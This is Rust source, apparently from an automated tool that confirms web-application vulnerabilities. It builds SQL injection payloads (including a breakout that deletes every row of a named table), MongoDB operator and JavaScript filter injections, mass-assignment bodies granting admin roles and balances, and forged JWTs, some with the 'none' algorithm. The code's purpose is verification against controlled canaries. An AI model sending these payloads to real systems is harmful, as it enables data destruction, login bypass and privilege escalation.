pub struct SqlBlindCase {
    pub truthy: Attempt,
    pub falsy_a: Attempt,
    pub falsy_b: Attempt,
    /// Per-leg literal tokens stripped from every response before the legs are compared, so legs that
    /// differ only by their own injected literal compare equal.
    pub volatile: Vec<String>,
}

/// The boolean-blind differential for a table-identifier injection (see [`SqlBlindCase`]), or `None`
/// when the finding is not an identifier-position injection the planner mapped. Each leg sends a
/// sub-select aliasing every referenced column to a single literal: `truthy` uses the same sentinel the
/// request binds into the handler's filter fields, so the fabricated row satisfies `WHERE col = ?`;
/// each falsy leg uses a distinct non-matching literal, so the row is filtered out. Nothing here is
/// tied to a specific app — the sub-select shape and the bound sentinel are mined from the SQL plan.
pub fn sql_blind_cases(probe: &Probe, canary: &Canary, nonce: u32) -> Option<SqlBlindCase> {
    let plan = probe.sql.as_ref()?;
    let bound = format!("jsssent{nonce}");
    let miss_a = format!("jssmiss{nonce}a{}", canary.token);
    let miss_b = format!("jssmiss{nonce}b{}", canary.token);
    let build = |row: &str| {
        let parts: Vec<String> = plan
            .columns
            .iter()
            .map(|col| format!("'{row}' as {}", col.name))
            .collect();
        format!("(select {})", parts.join(", "))
    };
    Some(SqlBlindCase {
        truthy: place_sql(probe, &build(&bound), &plan.body_fields, &bound),
        falsy_a: place_sql(probe, &build(&miss_a), &plan.body_fields, &bound),
        falsy_b: place_sql(probe, &build(&miss_b), &plan.body_fields, &bound),
        volatile: vec![bound, miss_a, miss_b],
    })
}

/// Whether a boolean-blind SQL differential reproduced: the truthy response differs from each falsy
/// response while the two falsy responses agree, all compared after the per-leg literals are removed so
/// legs that differ only by their own injected literal collapse to the same text. A handler that
/// rejects every non-allowlisted identifier, or that never branches on whether the row was found,
/// leaves the truthy and falsy responses equal and does not reproduce.
pub fn sql_blind_reproduced(
    truthy: &str,
    falsy_a: &str,
    falsy_b: &str,
    volatile: &[String],
) -> bool {
    let strip = |text: &str| {
        let mut out = text.to_owned();
        for token in volatile {
            out = out.replace(token, "");
        }
        out
    };
    let t = strip(truthy);
    let fa = strip(falsy_a);
    let fb = strip(falsy_b);
    t != fa && t != fb && fa == fb
}

/// Whether the difference comes from the condition: asked four more times in turns, the request with
/// the false one gives `falsy` and the one with the true one never does. A page that shows one of two
/// texts by chance passes the first three requests one time in four.
pub fn sql_difference_stays(
    mut ask: impl FnMut(bool) -> Option<String>,
    falsy: &str,
    volatile: &[String],
) -> bool {
    (0..4).all(|_| match (ask(false), ask(true)) {
        (Some(no), Some(yes)) => sql_blind_reproduced(&yes, falsy, &no, volatile),
        _ => false,
    })
}

/// A destructive table-identifier SQL-injection oracle (see [`SqlPlan::delete`]): canary table names
/// to plant with a single row before the request, the row's unique key values (chosen distinct from
/// anything the request binds, so the handler's own bound `WHERE` cannot match them), and two
/// otherwise-identical requests. `benign` carries a plain identifier naming the target table, so the
/// handler runs its real `DELETE` with its bound filter — which, not matching the planted row, must
/// leave it. `breakout` closes the identifier's quote and appends `WHERE 1 = 1` (plus the exact
/// placeholder count the statement binds, then a comment), forcing the filter true so every row of
/// the named table is deleted. The injection is proved when the planted row survives `benign` but is
/// gone after `breakout`, while a sibling canary table the request never names is untouched.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SqlDeleteOracle {
    /// The table named by both requests' identifier; planted with one row before the request.
    pub table: String,
    /// A second canary table the request never names; planted with one row as the directedness
    /// control (it must survive the breakout, proving the delete was aimed by the injected name).
    pub sibling: String,
    /// Every column referenced by the destructive statement. The sandbox creates all of them in the
    /// canary tables so the real statement can prepare and execute regardless of the application's
    /// schema names.
    pub columns: Vec<String>,
    /// The value planted in every referenced column, chosen distinct from the request's sentinel
    /// bindings so the handler's original `WHERE` cannot match the negative-control row.
    pub planted_value: String,
    /// A request carrying a plain identifier (the bare table name): the handler's real `DELETE` with
    /// its bound filter, which must not match the planted row.
    pub benign: Attempt,
    /// A request whose identifier breaks out of the table position and forces the filter true.
    pub breakout: Attempt,
}

/// The destructive-delete oracle for a table-identifier injection (see [`SqlDeleteOracle`]), or
/// `None` when the finding is not a destructive identifier injection the planner mapped. The table
/// and row tokens are all-lowercase and slash-free, so a handler that lowercases or path-splits the
/// identifier before the sink does not alter the name the breakout targets. Nothing here is tied to a
/// specific app: the quote, placeholder count and body fields are mined from the SQL plan.
pub fn sql_delete_oracle(probe: &Probe, canary: &Canary, nonce: u32) -> Option<SqlDeleteOracle> {
    let plan = probe.sql.as_ref()?;
    let delete = plan.delete.as_ref()?;
    let columns: Vec<String> = plan
        .columns
        .iter()
        .map(|column| column.name.clone())
        .collect();
    if columns.is_empty() {
        return None;
    }
    let table = format!("jssdt{}{nonce}", canary.token);
    let sibling = format!("jssds{}{nonce}", canary.token);
    let planted_value = format!("jssrow{}{nonce}", canary.token);
    let sentinel = format!("jsssent{nonce}");
    let close = match delete.quote {
        Some('[') => "]",
        Some('`') => "`",
        Some('"') => "\"",
        _ => "",
    };
    // One `? IS NULL` per bound placeholder keeps the effective statement's placeholder count equal
    // to the number of values the handler binds, so `.run(...)` accepts the binding; `OR 1 = 1`
    // dominates the filter, and `--` comments the statement's original tail.
    let tail: String = (0..delete.placeholders).map(|_| " OR ? IS NULL").collect();
    let breakout_value = format!("{table}{close} WHERE 1 = 1{tail} --");
    Some(SqlDeleteOracle {
        benign: place_sql(probe, &table, &plan.body_fields, &sentinel),
        breakout: place_sql(probe, &breakout_value, &plan.body_fields, &sentinel),
        table,
        sibling,
        columns,
        planted_value,
    })
}

/// A boolean-based SQL-injection differential for a value-position injection (`WHERE email =
/// '${x}'`): three otherwise-identical requests whose tainted value breaks out of the enclosing quote
/// and appends a boolean before a line comment that neutralizes the statement's remaining text.
/// `truthy` carries an always-true boolean (`' OR 1=1 -- `), so the statement's `WHERE` is satisfied;
/// `falsy_a`/`falsy_b` carry always-false booleans (`' OR 1=2 -- `, `' OR 1=3 -- `). The injection is
/// proved when the truthy response differs from both falsy responses while the two falsy responses
/// agree: the legs differ only in the truth value of the injected boolean, so a response difference can
/// come only from the database evaluating injected SQL — a bound parameter would treat all three as the
/// same literal string and leave every response identical.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SqlValueCase {
    pub truthy: Attempt,
    pub falsy_a: Attempt,
    pub falsy_b: Attempt,
}

/// The value-position boolean differentials for a finding the planner mapped to a quoted value
/// position (see [`Probe::sql_value`]), or an empty vector when it did not. One case per comment style,
/// so a statement whose remaining text one comment marker fails to neutralize is still reached by
/// another; the exercise phase tries each until one reproduces. Nothing here is tied to a specific app:
/// the quote and the field the value enters are mined from the finding and the SQL plan.
pub fn sql_value_cases(probe: &Probe, canary: &Canary) -> Vec<SqlValueCase> {
    let Some(value) = probe.sql_value.as_ref() else {
        return Vec::new();
    };
    let q = value.quote;
    // Close the grouping parens the original predicate left open, so once the trailing comment removes
    // the statement's original closers the parens still balance and the leg is valid SQL rather than a
    // uniform syntax error.
    let closers = ")".repeat(value.open_parens);
    // A prefix that matches nothing precedes the quote so the predicate the tainted value sits in is
    // *false* before the injected boolean is OR-ed in: for a plain equality (`email = '<prefix>'`) and
    // a `LIKE` contains (`name LIKE '%<prefix>'`) alike the original comparison fails, so the response
    // reflects only the injected boolean — `OR 1=1` matches, `OR 1=2`/`OR 1=3` do not. Without it a
    // `LIKE '%'` left by an empty breakout matches every row and the legs never differ.
    let prefix = format!("jssqlv{}", canary.token);
    // `-- ` is a SQL line comment in SQLite, Postgres and MySQL (with the trailing space); the other
    // flavors broaden coverage to engines/positions where it does not neutralize the tail.
    let comments = ["-- ", "-- -", "#", ";-- "];
    comments
        .iter()
        .map(|comment| {
            let leg = |boolean: &str| {
                let breakout = format!("{prefix}{q}{closers} OR {boolean}{comment}");
                place_sql(probe, &breakout, &[], "")
            };
            SqlValueCase {
                truthy: leg("1=1"),
                falsy_a: leg("1=2"),
                falsy_b: leg("1=3"),
            }
        })
        .collect()
}

/// A form-urlencoded twin of a value-position boolean case, for a body-sourced injection on a route
/// whose body parser reads form submissions but not JSON. An Express app that mounts only
/// `express.urlencoded` (never `express.json`) before the route leaves `req.body` unparsed for a JSON
/// request — so a JSON-body leg never carries the tainted value to the sink — while the same fields in
/// `application/x-www-form-urlencoded` reach the handler. Returns `None` when any leg has no faithful
/// urlencoded form (see [`urlencoded_twin`]), e.g. a query- or path-sourced case with no body.
pub fn sql_value_case_twin(case: &SqlValueCase) -> Option<SqlValueCase> {
    Some(SqlValueCase {
        truthy: urlencoded_twin(&case.truthy)?,
        falsy_a: urlencoded_twin(&case.falsy_a)?,
        falsy_b: urlencoded_twin(&case.falsy_b)?,
    })
}

/// Three otherwise-identical NoSQL requests: one match-all operator and two independent
/// match-none controls. Only a database interpreting the object as an operator should make the
/// first response differ while both controls agree.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct NosqlCase {
    pub field: String,
    pub match_all: Attempt,
    pub match_none_eq: Attempt,
    pub match_none_in: Attempt,
    /// The absent scalar token injected inside the operator objects, so a response that echoes the
    /// payload (a cast-error message, say) can be normalized out before the controls are compared.
    pub absent: String,
    /// The per-probe unique numeric values this case stamps into its unconstrained body siblings
    /// (one per `match_all`/`match_none_eq`/`match_none_in`). A write handler that inserts the request
    /// under a unique key (`register`) gets a distinct key each probe, and the DB-state differential
    /// uses these to exclude the probe's own inserted documents when measuring whether the injected
    /// operator changed a pre-existing document. Empty for a query case or a case with no siblings.
    pub identity: Vec<String>,
}

const NOSQL_FIELDS: [&str; 15] = [
    "id", "_id", "user", "userId", "user_id", "username", "email", "login", "uid", "name",
    "handle", "token", "key", "slug", "account",
];

pub fn nosql_cases(probe: &Probe, canary: &Canary, nonce: u32) -> Vec<NosqlCase> {
    let absent = nosql_absent_token(canary, nonce);
    let primary = match &probe.entry {
        Entry::Query(name) | Entry::Body(Some(name)) => Some(name.clone()),
        _ => None,
    };
    let mut fields = Vec::new();
    if let Some(name) = &primary {
        fields.push(name.clone());
    } else {
        // When static analysis resolved the request member that reaches the filter, keep the
        // differential bound to that member. Trying unrelated common names (`id`, `token`, ...)
        // can change unrelated handler behavior while the planned sink merely happens to execute,
        // making the sink marker look causal even though the operator never entered its query.
        // A whole-object filter (`findOne(req.body)`) deliberately has no primary member; only in
        // that genuinely unresolved shape do we enumerate conventional document keys.
        for name in NOSQL_FIELDS {
            fields.push(name.to_owned());
        }
    }
    let mut cases = Vec::new();
    if let (Some(field), Some(filler)) = (&primary, &probe.body_query_override) {
        cases.push(nosql_body_query_override_case(
            probe, field, filler, &absent,
        ));
    }
    // A distinct numeric identity base per case so inserted-document keys never collide across cases.
    let id_origin = (nonce as u64).wrapping_mul(1000).wrapping_add(1_000_000);
    cases.extend(fields.iter().enumerate().map(|(index, field)| {
        let id_base = id_origin.wrapping_add((index as u64) * 10);
        match &probe.entry {
            Entry::Query(_) => nosql_query_case(probe, field, &absent),
            _ => nosql_body_case(probe, field, &absent, id_base),
        }
    }));
    cases
}

/// A per-probe 24-hex value that casts as a MongoDB ObjectId but does not match seeded data.
fn nosql_absent_token(canary: &Canary, nonce: u32) -> String {
    let mut hex: String = canary
        .token
        .chars()
        .filter(char::is_ascii_hexdigit)
        .flat_map(char::to_lowercase)
        .collect();
    hex.push_str(&format!("{nonce:08x}"));
    let mut out: String = hex.chars().take(24).collect();
    while out.len() < 24 {
        out.push('0');
    }
    out
}

/// The request of a [`NosqlCase`] with another value in its field: an operator object, or a text. `turn` tells the
/// requests of one proof apart, where the handler stores the other fields under a unique key.
pub fn nosql_question(
    probe: &Probe,
    field: &str,
    value: &serde_json::Value,
    nonce: u32,
    turn: u64,
) -> (Attempt, String) {
    let identity = 900_000_000 + u64::from(nonce) * 1000 + turn;
    let operator = value.as_object().and_then(|it| it.iter().next());
    let attempt = match (&probe.entry, &probe.body_query_override) {
        (_, Some(filler)) => {
            let (operator, value) = operator.map_or(("$eq", value), |(name, it)| (name, it));
            nosql_override_attempt(probe, field, filler, operator, value.clone())
        }
        (Entry::Query(_), None) => match operator {
            Some((operator, value)) => nosql_query_attempt(probe, field, |name| {
                operator_in_query(name, operator, value.clone())
            }),
            None => nosql_query_attempt(probe, field, |name| {
                in_query(name, value.as_str().unwrap_or_default())
            }),
        },
        _ => nosql_body_attempt(probe, field, &value.to_string(), identity),
    };
    (attempt, identity.to_string())
}

/// A request whose value ends the comparison before it in the JavaScript of a store's filter
/// (`find({ $where: 'this.a == ' + id })`) and adds a condition of its own, and that value. `quote` is the one
/// that the value stands in. An array is equal to its only element as text in JavaScript alone: a database that
/// takes the value as text, or an SQL statement elsewhere in the route, makes no difference of it.
pub fn filter_code_attempt(
    probe: &Probe,
    quote: Option<char>,
    number: u32,
    holds: bool,
) -> (Attempt, String) {
    let other = number + u32::from(!holds);
    let value = match quote {
        Some(quote) => format!("{quote}||[{number}]=={quote}{other}"),
        None => format!("0||[{number}]=={other}"),
    };
    let verb = probe.method.verb(&probe.entry);
    let attempt = place(probe, verb, &value, Signal::InResponse);
    (attempt, value)
}

/// An answer without the operator objects, times, and `own` texts of the request that it repeats.
pub fn nosql_answer(body: &str, own: &[&str]) -> String {
    let plain = normalize_nosql_echo(body, "");
    own.iter()
        .filter(|text| !text.is_empty())
        .fold(plain, |plain, text| plain.replace(text, "<own>"))
}

fn nosql_has_unique_identity(probe: &Probe, field: &str) -> bool {
    let primary = match &probe.entry {
        Entry::Query(name) | Entry::Body(Some(name)) => Some(name),
        _ => None,
    };
    probe.nosql_inserts_before_sink
        && (probe.siblings.iter().any(|(key, value)| {
            key != field && value == ENVELOPE_PLACEHOLDER && nosql_identity_sibling(key)
        }) || primary.is_some_and(|name| name != field && nosql_identity_sibling(name)))
}

fn nosql_body_attempt(probe: &Probe, field: &str, operator: &str, identity: u64) -> Attempt {
    let verb = probe.method.verb(&Entry::Body(None));
    let primary = match &probe.entry {
        Entry::Query(name) | Entry::Body(Some(name)) => Some(name),
        _ => None,
    };
    // When the handler iterates this field and queries each element (`for (const d of device_names)
    // findOne({ name: d })`), the operator is the per-element filter and the field must stay an array
    // (an `.isArray()` validator rejects a bare operator object outright). Ride the operator inside a
    // one-element array for the iterated field only; other probed field names keep the direct form.
    let wrap_array = probe.array_element && primary.is_some_and(|name| name == field);
    let has_unique_identity = nosql_has_unique_identity(probe, field);
    let primary_operator = if wrap_array {
        format!("[{operator}]")
    } else {
        operator.to_owned()
    };
    let mut members = probe.siblings.clone();
    if let Some(name) = primary
        && name != field
        && members.iter().all(|(key, _)| key != name)
    {
        members.push((name.clone(), ENVELOPE_PLACEHOLDER.to_owned()));
    }
    members.retain(|(key, _)| key != field);
    let mut obj = format!("{{\"{}\":{primary_operator}", json_escape(field));
    for (key, value) in &members {
        // An unconstrained generic filler becomes a per-probe-unique numeric value: a
        // registration-style handler that inserts the request under a unique key (`username`) then
        // gets a distinct key on each of the three probes instead of colliding, and a numeric
        // field (`coin: Number`) casts cleanly from the digits. A constrained filler (a validator
        // type, an equality-guarded literal) is kept verbatim so its guard still passes. For a
        // document-filtering sink the opposite is needed: the sibling is ANDed into the query, so
        // it must stay one constant string across all three probes (and match the seeded record)
        // and remain a string the handler can call `.toLowerCase()`/`.trim()` on, never a number.
        let (value, raw_operator) = if value == NOSQL_OPERATOR_PLACEHOLDER {
            (operator.to_owned(), true)
        } else if probe.nosql_inserts_before_sink
            && value == "jsspector"
            && nosql_identity_sibling(key)
        {
            (format!("jsspector-{identity}"), false)
        } else if value == ENVELOPE_PLACEHOLDER {
            if (probe.nosql_lookup && !probe.nosql_inserts_before_sink) || has_unique_identity {
                (ENVELOPE_PLACEHOLDER.to_owned(), false)
            } else {
                (identity.to_string(), false)
            }
        } else {
            (value.clone(), false)
        };
        obj.push_str(&format!(
            ",\"{}\":{}",
            json_escape(key),
            if raw_operator {
                value
            } else {
                json_member_value(&value)
            }
        ));
    }
    obj.push('}');
    Attempt {
        verb,
        target: fill_remaining(&probe.path, &probe.path_fillers),
        body: Some(nested::in_place(obj)),
        headers: vec![("Content-Type".to_owned(), "application/json".to_owned())],
        signal: Signal::InResponse,
    }
}

fn nosql_body_case(probe: &Probe, field: &str, absent: &str, id_base: u64) -> NosqlCase {
    let has_unique_identity = nosql_has_unique_identity(probe, field);
    let body =
        |operator: String, identity: u64| nosql_body_attempt(probe, field, &operator, identity);
    NosqlCase {
        field: field.to_owned(),
        match_all: body(
            format!("{{\"$ne\":\"{}\"}}", json_escape(absent)),
            id_base + 1,
        ),
        match_none_eq: body(
            format!("{{\"$eq\":\"{}\"}}", json_escape(absent)),
            id_base + 2,
        ),
        match_none_in: body("{\"$in\":[]}".to_owned(), id_base + 3),
        absent: absent.to_owned(),
        identity: [id_base + 1, id_base + 2, id_base + 3]
            .into_iter()
            .map(|identity| {
                if has_unique_identity {
                    format!("jsspector-{identity}")
                } else {
                    identity.to_string()
                }
            })
            .collect(),
    }
}

/// Registration-style handlers commonly constrain the inserted document with a unique username,
/// email, handle, or login. The generic string filler is valid for those fields, but reusing it
/// across the positive and negative controls makes the controls fail at the unique index before
/// they reach the vulnerable lookup. Keep the list deliberately limited to identity-shaped keys;
/// values such as `role` may be enum constrained and must remain unchanged.
fn nosql_identity_sibling(key: &str) -> bool {
    matches!(
        key.to_ascii_lowercase().as_str(),
        "username" | "email" | "handle" | "login" | "account" | "user"
    )
}

/// Place MongoDB operators in the query parameter actually consumed by a query-sourced sink.
fn nosql_query_case(probe: &Probe, field: &str, absent: &str) -> NosqlCase {
    let attempt = |operator: &str, value: serde_json::Value| {
        nosql_query_attempt(probe, field, |name| {
            operator_in_query(name, operator, value.clone())
        })
    };
    NosqlCase {
        field: field.to_owned(),
        match_all: attempt("$ne", absent.into()),
        match_none_eq: attempt("$eq", absent.into()),
        match_none_in: attempt("$in", serde_json::json!([absent])),
        absent: absent.to_owned(),
        identity: Vec::new(),
    }
}

/// The request with `sent` in the query, the parameters of the field.
fn nosql_query_attempt(probe: &Probe, field: &str, sent: impl Fn(&str) -> String) -> Attempt {
    let mut target = fill_remaining(&probe.path, &probe.path_fillers);
    let sep = if target.contains('?') { '&' } else { '?' };
    target.push_str(&format!("{sep}{}", sent(field)));
    for (key, value) in &probe.siblings {
        // A sibling of the same name would turn the operator object into a mixed array/object and
        // hide the operator; the probed field carries the operator, so skip any sibling colliding
        // with it.
        if key == field {
            continue;
        }
        target.push_str(&format!("&{}", in_query(key, value)));
    }
    Attempt {
        verb: probe.method.verb(&Entry::Query(field.to_owned())),
        target,
        body: None,
        headers: Vec::new(),
        signal: Signal::InResponse,
    }
}

/// A body/query validation bypass: keep a validator-typed scalar in the JSON body, then place the
/// same-named MongoDB operator in the query string. A handler that merges `{ ...body, ...query }`
/// validates the scalar first but consumes the later query object at the sink.
fn nosql_body_query_override_case(
    probe: &Probe,
    field: &str,
    body_filler: &str,
    absent: &str,
) -> NosqlCase {
    let attempt = |operator: &str, value: serde_json::Value| {
        nosql_override_attempt(probe, field, body_filler, operator, value)
    };
    NosqlCase {
        field: field.to_owned(),
        match_all: attempt("$ne", absent.into()),
        match_none_eq: attempt("$eq", absent.into()),
        match_none_in: attempt("$in", serde_json::json!([absent])),
        absent: absent.to_owned(),
        identity: Vec::new(),
    }
}

fn nosql_override_attempt(
    probe: &Probe,
    field: &str,
    body_filler: &str,
    operator: &str,
    value: serde_json::Value,
) -> Attempt {
    let mut target = fill_remaining(&probe.path, &probe.path_fillers);
    let sep = if target.contains('?') { '&' } else { '?' };
    target.push_str(&format!(
        "{sep}{}",
        operator_in_query(field, operator, value)
    ));
    let mut members = probe.siblings.clone();
    members.retain(|(name, _)| name != field);
    let mut body = format!(
        "{{\"{}\":{}",
        json_escape(field),
        json_member_value(body_filler)
    );
    for (name, value) in members {
        body.push_str(&format!(
            ",\"{}\":{}",
            json_escape(&name),
            json_member_value(&value)
        ));
    }
    body.push('}');
    Attempt {
        verb: probe.method.verb(&probe.entry),
        target,
        body: Some(nested::in_place(body)),
        headers: vec![("Content-Type".to_owned(), "application/json".to_owned())],
        signal: Signal::InResponse,
    }
}

/// Whether the three responses prove the object was interpreted as a database operator. Operator
/// objects echoed in cast errors are normalized before comparison; a pure input-echo response then
/// normalizes identically for all three cases and cannot become a false proof.
pub fn nosql_reproduced(
    match_all: &str,
    match_none_eq: &str,
    match_none_in: &str,
    absent: &str,
) -> bool {
    let all = normalize_nosql_echo(match_all, absent);
    let none_eq = normalize_nosql_echo(match_none_eq, absent);
    let none_in = normalize_nosql_echo(match_none_in, absent);
    none_eq == none_in && all != none_eq && !all.trim().is_empty()
}

fn normalize_nosql_echo(response: &str, absent: &str) -> String {
    let normalized = normalize_timestamps(&normalize_operator_objects(response));
    if absent.is_empty() {
        normalized
    } else {
        normalized.replace(absent, "<probe-token>")
    }
}

/// Replaces ISO-8601 date/datetime substrings (`2026-11-07T07:18:35.245Z`, with or without a
/// timezone offset) with a fixed placeholder. A handler often stamps its response with the current
/// time (`refreshed_at: new Date()`); that value differs on every request and would otherwise make
/// two otherwise-identical match-none responses compare unequal, hiding a genuine differential. The
/// substitution removes only this non-semantic noise — it can make responses compare *more* equal,
/// never manufacture a difference — so it cannot turn a non-reproduction into a false proof.
fn normalize_timestamps(input: &str) -> String {
    let bytes = input.as_bytes();
    let mut out = String::with_capacity(input.len());
    let mut i = 0;
    while i < bytes.len() {
        if let Some(len) = iso8601_len(&input[i..]) {
            out.push_str("<ts>");
            i += len;
        } else {
            // ASCII fast path; fall back to the char at `i` for any multibyte sequence.
            let Some(ch) = input[i..].chars().next() else {
                break;
            };
            out.push(ch);
            i += ch.len_utf8();
        }
    }
    out
}

/// The byte length of an ISO-8601 date (`YYYY-MM-DD`) or datetime (`YYYY-MM-DDThh:mm:ss[.sss][Z|±hh:mm]`)
/// at the start of `s`, or `None` when `s` does not begin with one.
fn iso8601_len(s: &str) -> Option<usize> {
    let b = s.as_bytes();
    if b.len() < 10 {
        return None;
    }
    let [
        year0,
        year1,
        year2,
        year3,
        b'-',
        month0,
        month1,
        b'-',
        day0,
        day1,
        ..,
    ] = b
    else {
        return None;
    };
    let date = [year0, year1, year2, year3, month0, month1, day0, day1]
        .iter()
        .all(|byte| byte.is_ascii_digit());
    if !date {
        return None;
    }
    let mut end = 10;
    if b.get(10).is_some_and(|byte| matches!(byte, b'T' | b' ')) {
        end = 11;
        while b
            .get(end)
            .is_some_and(|byte| byte.is_ascii_digit() || matches!(byte, b':' | b'.' | b'+' | b'-'))
        {
            end += 1;
        }
        if b.get(end) == Some(&b'Z') {
            end += 1;
        }
    }
    Some(end)
}

/// Replaces flat serialized Mongo operator objects while leaving their surrounding response intact.
fn normalize_operator_objects(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let mut rest = input;
    while let Some(open) = rest.find('{') {
        out.push_str(&rest[..open]);
        let after = &rest[open + 1..];
        if let Some(close) = after.find('}') {
            let inner = &after[..close];
            if !inner.contains('{') && contains_mongo_operator(inner) {
                out.push_str("<op>");
                rest = &after[close + 1..];
                continue;
            }
        }
        out.push('{');
        rest = after;
    }
    out.push_str(rest);
    out
}

fn contains_mongo_operator(inner: &str) -> bool {
    inner
        .as_bytes()
        .windows(2)
        .any(|pair| pair.first() == Some(&b'$') && pair.get(1).is_some_and(u8::is_ascii_alphabetic))
}

fn body_fields(class: VulnClass) -> &'static [&'static str] {
    match class {
        VulnClass::Ssrf => &["url", "uri", "host", "endpoint", "target", "callback"],
        VulnClass::PathTraversal => &["path", "file", "filename", "name"],
        VulnClass::CommandInjection => &["command", "cmd", "input", "host"],
        VulnClass::CodeInjection => &["code", "script", "input"],
        _ => &[],
    }
}

/// Two per-run factors and their product for an interpreter oracle. The request carries only
/// `left*right`; the response must contain `product`. Seeding from the canary keeps concurrent runs
/// distinct, while a domain byte gives shell and JavaScript probes different values.
fn arithmetic_proof(canary: &Canary, nonce: u32, domain: u8) -> (u32, u32, String) {
    let mut seed = 0x811c_9dc5_u32 ^ nonce ^ u32::from(domain);
    for byte in canary.token.bytes() {
        seed ^= u32::from(byte);
        seed = seed.wrapping_mul(0x0100_0193);
    }
    let left = 10_007 + seed % 8_993;
    let right = 31 + (seed.rotate_left(13) % 66);
    (left, right, (left * right).to_string())
}

/// Fields a route rarely means its client to set, written the ways models name them: first with the
/// value that grants the most (a role, a flag, a balance), which a control write without them must
/// not show; then with the per-run token as a text value (a free-text column proves itself).
pub(super) fn privileged_fields(token: &str) -> [Vec<(&'static str, serde_json::Value)>; 2] {
    use serde_json::json;
    [
        vec![
            ("role", json!("admin")),
            ("isAdmin", json!(true)),
            ("is_admin", json!(true)),
            ("admin", json!(true)),
            ("verified", json!(true)),
            ("isVerified", json!(true)),
            ("emailVerified", json!(true)),
            ("email_verified", json!(true)),
            ("approved", json!(true)),
            ("balance", json!(1_000_000)),
            ("credits", json!(1_000_000)),
        ],
        [
            "role",
            "plan",
            "tier",
            "accountType",
            "userType",
            "permissions",
        ]
        .into_iter()
        .map(|name| (name, json!(token)))
        .collect(),
    ]
}

/// The writes of a mass-assignment proof: the route's own required fields, a field no model has
/// (named after the per-run token), and each set of [`privileged_fields`], as a JSON body (or the
/// query, for a route that writes its whole query).
fn mass_assignment_attempts(probe: &Probe, canary: &Canary, verb: &'static str) -> Vec<Attempt> {
    let unknown = format!("jss_{}", canary.token);
    let signal = Signal::PersistedFields {
        unknown: unknown.clone(),
    };
    let target = fill_remaining(&probe.path, &probe.path_fillers);
    privileged_fields(&canary.token)
        .into_iter()
        .map(|fields| {
            let mut object = serde_json::Map::new();
            for (name, value_of) in probe.siblings.iter().chain(&probe.body_requires) {
                let value = typed_member(value_of);
                let text = || serde_json::Value::String(value_of.clone());
                object.insert(name.clone(), value.unwrap_or_else(text));
            }
            object.insert(
                unknown.clone(),
                serde_json::Value::String(canary.token.clone()),
            );
            for (name, value) in fields {
                object.entry(name.to_owned()).or_insert(value);
            }
            match &probe.entry {
                Entry::Query(_) => {
                    let query = object
                        .iter()
                        .map(|(name, value)| {
                            let text = match value {
                                serde_json::Value::String(text) => text.clone(),
                                other => other.to_string(),
                            };
                            format!("{}={}", encode(name), encode(&text))
                        })
                        .collect::<Vec<_>>()
                        .join("&");
                    let separator = if target.contains('?') { '&' } else { '?' };
                    Attempt {
                        verb,
                        target: format!("{target}{separator}{query}"),
                        body: None,
                        headers: Vec::new(),
                        signal: signal.clone(),
                    }
                }
                entry => {
                    let body = match entry {
                        Entry::Body(Some(field)) => {
                            let mut outer = serde_json::Map::new();
                            outer.insert(field.clone(), serde_json::Value::Object(object));
                            serde_json::Value::Object(outer)
                        }
                        _ => serde_json::Value::Object(object),
                    };
                    Attempt {
                        verb,
                        target: target.clone(),
                        body: Some(nested::in_place(body.to_string())),
                        headers: vec![("Content-Type".to_owned(), "application/json".to_owned())],
                        signal: signal.clone(),
                    }
                }
            }
        })
        .collect()
}

/// HMAC-SHA256 (RFC 2104), the signature of an `HS256` token.
fn hmac_sha256(key: &[u8], message: &[u8]) -> [u8; 32] {
    use sha2::{Digest, Sha256};
    let mut block = [0_u8; 64];
    let digest;
    let key = if key.len() > 64 {
        digest = Sha256::digest(key);
        digest.as_slice()
    } else {
        key
    };
    for (slot, byte) in block.iter_mut().zip(key) {
        *slot = *byte;
    }
    let inner_pad: Vec<u8> = block.iter().map(|b| b ^ 0x36).collect();
    let outer_pad: Vec<u8> = block.iter().map(|b| b ^ 0x5c).collect();
    let inner = Sha256::new()
        .chain_update(&inner_pad)
        .chain_update(message)
        .finalize();
    Sha256::new()
        .chain_update(&outer_pad)
        .chain_update(inner)
        .finalize()
        .into()
}

/// A JSON Web Token with `claims`, signed `HS256` with `secret`, or unsigned (`none`).
pub(super) fn forge_token(claims: &serde_json::Value, secret: Option<&str>) -> String {
    forge_token_with(&serde_json::json!({ "typ": "JWT" }), claims, secret)
}

/// [`forge_token`], with what else its header says.
pub(super) fn forge_token_with(
    header: &serde_json::Value,
    claims: &serde_json::Value,
    secret: Option<&str>,
) -> String {
    let encode = |bytes: &[u8]| base64(bytes, true).trim_end_matches('=').to_owned();
    let mut header = header.clone();
    if let Some(header) = header.as_object_mut() {
        let alg = if secret.is_some() { "HS256" } else { "none" };
        header.insert("alg".to_owned(), alg.into());
    }
    let unsigned = format!(
        "{}.{}",
        encode(header.to_string().as_bytes()),
        encode(claims.to_string().as_bytes())
    );
    match secret {
        Some(secret) => {
            let signature = hmac_sha256(secret.as_bytes(), unsigned.as_bytes());
            format!("{unsigned}.{}", encode(&signature))
        }
        None => format!("{unsigned}."),
    }
}

/// The bytes of a part of a token.
pub(super) fn from_base64url(text: &str) -> Option<Vec<u8>> {
    let (mut held, mut bits) = (0_u32, 0_u32);
    let mut bytes = Vec::with_capacity(text.len());
    for c in text.bytes() {
        let six = match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'-' | b'+' => 62,
            b'_' | b'/' => 63,
            b'=' => continue,
            _ => return None,
        };
        held = (held << 6) | u32::from(six);
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            bytes.push(u8::try_from((held >> bits) & 0xff).ok()?);
        }
    }
    Some(bytes)
}

/// Requests carrying a token that the run forged, in each place where apps commonly read one: the
/// `Authorization` header, a cookie, the header alone without `Bearer`, and headers of their own. The
/// refused twin of each is signed wrongly.
fn forged_token_attempts(probe: &Probe, canary: &Canary, verb: &'static str) -> Vec<Attempt> {
    let Some(forge) = &probe.token_forge else {
        return Vec::new();
    };
    let contents = super::forging::contents(None, "", &canary.token);
    let header = serde_json::json!({ "typ": "JWT" });
    let tokens = super::forging::signed_here(forge, &header, &contents, &canary.token);
    let target = fill_remaining(&probe.path, &probe.path_fillers);
    let places: [(&[&str], &str); 4] = [
        (&["Authorization"], "Bearer {token}"),
        (
            &["Cookie"],
            "token={token}; jwt={token}; access_token={token}; accessToken={token}; auth={token}",
        ),
